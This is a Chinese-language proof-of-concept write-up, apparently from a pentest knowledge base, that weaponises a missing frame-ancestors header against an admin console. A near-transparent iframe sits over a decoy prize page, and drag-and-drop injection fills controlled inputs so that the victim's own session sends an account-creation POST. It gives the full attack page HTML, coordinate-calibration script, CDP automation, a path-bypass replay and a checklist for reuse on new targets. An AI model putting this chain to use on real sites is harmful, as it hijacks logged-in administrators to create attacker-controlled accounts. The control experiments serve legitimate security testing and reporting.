# 点击劫持武器化：透明 iframe + 原生拖放注入受控输入 → 以受害者会话发出真实写请求

> 配套条目：`clickjacking-missing-xfo-csp-frame-ancestors-console`
> （那条只证明"响应头缺失、可被任意 origin 嵌入"，low；本条是把它推到"可执行写操作"的完整 PoC，medium。两条互补，不是重复。）

## 0. 一句话

跨源 iframe 以 `opacity:0.0001` 铺满视口 → 诱饵坐标与真实控制台像素对齐 → 点击命中 iframe 内「添加总控」→
原生 HTML5 DataTransfer 拖放把攻击者值注入三个受控输入（按钮 `disabled` 由 true 翻 false）→
最后一次点击让控制台**以自身 origin、携带受害者凭据**发出 body 完全由攻击者控制的 `POST /api/admin/users`。

## 1. 适用面与前置（缺一不可）

1. 控制台 HTML 响应**无** `X-Frame-Options`、CSP 无 `frame-ancestors`（判定方法见配套条目，必须逐路径测、用 GET）。
2. 目标存在"一次填多个字段"的弹窗式写操作（新建账号 / 改密 / 删用户 / 导出），字段是 SPA **受控输入**（Svelte `bind:value`、Vue `v-model`、React controlled input）。
3. 受害者已在同一浏览器登录控制台，且角色足够（例：`GET /api/v1/auth/me` → 200 且 `role=MASTER`）。
4. 该操作**无二次口令 / 无 confirm 层**（有的话本链基本失效）。
5. 攻击者只控制一个 HTML 页；**不需要**读取 iframe 内任何同源内容。

## 2. 影响的诚实边界（先看这段再定级）

- 本链**不绕过服务端鉴权**，它借用的是受害者浏览器里已有的会话。
- 因此"账号能否真正建成"取决于受害者当时会话是否有效且角色足够。
- 无真实受害者会话时，能证明的只有两件事：
  1. UI 层被完整劫持（点击/拖放/状态更新全部发生）；
  2. 目标站**真实发出**了 body 由攻击者控制的写请求。
- 定级口径：medium。若一键操作不可逆且无二次确认可上调；若有二次口令确认应下调。

## 3. 复现步骤

统一占位：`<CONSOLE>` = 控制台域名；`<USER>/<PASS>/<NAME>` = 攻击者自定义值；
后端路径以 `POST /api/admin/users` 为例（换目标时替换为实际写接口）。

### 3.1 先确认可嵌入（响应头）

```bash
curl -sk --noproxy '*' -D - -o NUL https://<CONSOLE>/users
# 判据：200 + text/html，且【无】X-Frame-Options、【无】Content-Security-Policy 的 frame-ancestors
```

浏览器侧必须忽略证书错误，否则 iframe 白屏会被误判成"不可嵌入"：

```python
ctx = browser.new_context(ignore_https_errors=True, viewport={"width":1280,"height":900})
```

### 3.2 标定坐标（换构建必重做）

在**真实控制台**（同视口，例 1280×900）里量真实控件的 bbox，再把 iframe 放在 `(0,0)`：
顶层坐标 = iframe 偏移 + 内坐标。

```js
// 在控制台页面本体（不是 iframe）执行
const b = [...document.querySelectorAll('button')]
  .find(e => /添加总控|Add (master|user)/.test(e.textContent));
const r = b.getBoundingClientRect();
console.log(r.x + r.width/2, r.y + r.height/2);   // 本例 → 1210,96（bbox 1164,80,92,32）
```

本环境实测到的一组坐标（1280×900，仅供对照，必须自己重量）：

| 目标 | 坐标 |
|---|---|
| 「添加总控」按钮 | (1210, 96) |
| `#new-username` | (640, 351) |
| `#new-display` | (640, 423) |
| `#new-password` | (640, 495) |
| 弹窗「继续」提交 | (829, 624) |

### 3.3 攻击页骨架

```html
<!doctype html><html><head><meta charset="utf-8"><title>领取奖励</title></head>
<body style="margin:0">
  <!-- 诱饵在下面，iframe 盖在上面且近乎透明 -->
  <div style="position:relative;z-index:1;padding:40px;font-family:sans-serif">
    <h2>恭喜，您有一次抽奖机会</h2>
    <button style="position:absolute;left:1150px;top:78px;width:120px;height:40px">立即领取</button>
  </div>

  <iframe id="cj" src="https://<CONSOLE>/users"
          style="opacity:0.0001;position:absolute;top:0;left:0;z-index:10;
                 border:0;width:1280px;height:900px"></iframe>
</body></html>
```

关键点：

- `opacity:0.0001` 而不是 `0` / `display:none`——后两者在部分浏览器不派发鼠标事件。
- iframe 的 z-index 必须高于诱饵，用户看到的"按钮"其实在 iframe 下方，点击穿透到控制台。
- 每次点击前先自检：`document.elementFromPoint(x,y)` 必须返回 `IFRAME#cj`。

### 3.4 打开建号弹窗

```js
document.elementFromPoint(1210, 96);   // 期望 → IFRAME#cj
// mouse.click(1210, 96) → iframe 内「添加总控」弹窗打开，#new-username 可见
```

### 3.5 拖放注入（本链核心）

**不要**用 `input.value = '...'`：Svelte/Vue/React 的受控输入不会因直接赋值而更新组件状态，
常见表现是"读回值在、提交按钮仍 disabled、抓包 body 为空"。

用原生 HTML5 拖放，`text/plain` 的内容由攻击者完全控制：

```html
<!-- 攻击页上的可拖元素：dragstart 时写入 payload -->
<div draggable="true" id="payload"
     ondragstart="event.dataTransfer.setData('text/plain', document.getElementById('v').value)">
  拖动此卡片到表单
</div>
```

自动化等价物（CDP，坐标就是第 3.2 步量的输入框中心）：

```python
def drag(page, x, y, value):
    data = {"items": [{"mimeType": "text/plain", "data": value}], "dragOperationsMask": 1}
    for t in ("dragEnter", "dragOver", "drop"):
        page.context.new_cdp_session(page).send("Input.dispatchDragEvent",
            {"type": t, "x": x, "y": y, "data": data})

drag(page, 640, 351, USER)
drag(page, 640, 423, NAME)
drag(page, 640, 495, PASS)
```

判据（缺一不可）：

1. iframe 内 `#new-username / #new-display / #new-password` 的 `input.value` 与注入值**逐字一致**；
2. 提交按钮 `disabled` 由 `true` 翻转为 `false`（这一条才证明组件状态真的更新了）。

### 3.6 提交并抓包

```python
# 该点 elementFromPoint 仍应为 IFRAME#cj
page.mouse.click(829, 624)
```

浏览器发出（Origin/Referer 都是目标站，说明是控制台自己发的，不是攻击页伪造的）：

```http
POST /api/admin/users HTTP/1.1
Host: <CONSOLE>
Origin: https://<CONSOLE>
Referer: https://<CONSOLE>/users
Authorization: Bearer <受害者token>
X-Console-Request: browser-v2
Content-Type: application/json

{"username":"<USER>","password":"<PASS>","displayName":"<NAME>","maxSubAgents":5}
```

抓取：

```python
def on_req(r):
    if r.method == "POST" and "/api/admin/users" in r.url:
        print(r.url, r.post_data)
page.on("request", on_req)
```

body 字段名应与生产 bundle 里复原的 DTO 逐字段一致（字段名/必填项以当前构建为准，换版本先静态复原）。

### 3.7 必做对照实验（别把"发出请求"说成"账号已建"）

| 对照 | 期望 | 说明 |
|---|---|---|
| 伪造 Bearer 直发 canonical 路径 | `401 {"code":40110,"message":"auth required"}`，actuator `http.server.requests` 的 `uri:/api/admin/users&method:POST` COUNT **不变** | 证明鉴权过滤器在 handler 之前拦下 |
| 同 body 走 `/api;x/admin/users`（矩阵参数绕过路径）重放 | `500 {"code":50000,"message":"internal error"}`，同 metric COUNT **+1** | 证明请求确实进了 handler；空 SecurityContext 触发 NPE，未落库 |
| 用 PoC 凭据打 `/api/v1/auth/login` | `401 {"code":40111,"message":"invalid credentials"}` | 证明账号确实没被创建 |
| 受害者未登录时渲染 | 帧内跳登录页、目标按钮计数 0 | 证明会话是必要条件 |

## 4. 判据表

| 现象 | 结论 |
|---|---|
| `elementFromPoint(x,y)` 返回 `IFRAME#cj` | 坐标对齐正确，点击会打到控制台 |
| 弹窗打开（`modal_open=true`） | 点击劫持已兑现为真实 UI 交互 |
| drop 后 `input.value` 三值逐字匹配 | 载荷已进入输入框 |
| 提交按钮 `disabled: true → false` | **组件状态**已更新（最强判据） |
| 捕获到 `POST /api/admin/users`，Origin=目标站、body 为攻击者值 | 越权写请求已由受害者浏览器发出 |
| metric COUNT 不变 + 401 40110 | 无会话时被过滤器拦下（预期，不算失败） |
| 用 PoC 凭据登录 401 40111 | 账号未创建（诚实结论） |

## 5. 常见失败原因

1. **只测响应头不测浏览器**：证书错误/CORP 让 iframe 白屏，误判为"不可嵌入"。用 `--ignore-certificate-errors` / `ignore_https_errors=True`。
2. **坐标靠猜**：`elementFromPoint` 不返回 IFRAME 就是没命中；必须先量 bbox 再换算。
3. **iframe 用 `opacity:0` 或 `display:none`**：事件不派发，点击永远落在诱饵上。
4. **JS 直接赋值**：受控输入不更新状态 → 按钮仍 disabled / body 为空。必须走真实输入路径（原生拖放、CDP `Input.insertText`、真实键盘）。
5. **拖放没指定 `mimeType: text/plain`**：输入框不接收。
6. **受害者在帧内是未登录态**：帧内跳登录页、按钮计数 0。先确认 `/api/v1/auth/me` 200 + 角色。
7. **前端换构建 / 多 CDN POP**：坐标、字段 id、DTO 字段名全变，重做 3.2 并从当前 bundle 复原 DTO。
8. **把"请求发出"当"操作成功"**：务必做 3.7 的三组对照。

## 6. 复用清单（换目标时按顺序改）

- [ ] `<CONSOLE>` 与目标 HTML 入口（哪一页有写操作弹窗）
- [ ] 写接口路径、需要的前置头（本例 `X-Console-Request: browser-v2`）、DTO 字段
- [ ] 用真实控制台重测所有 bbox（至少 5 个坐标）
- [ ] 确认受害者角色与「无二次确认」
- [ ] 跑 3.7 三组对照再下结论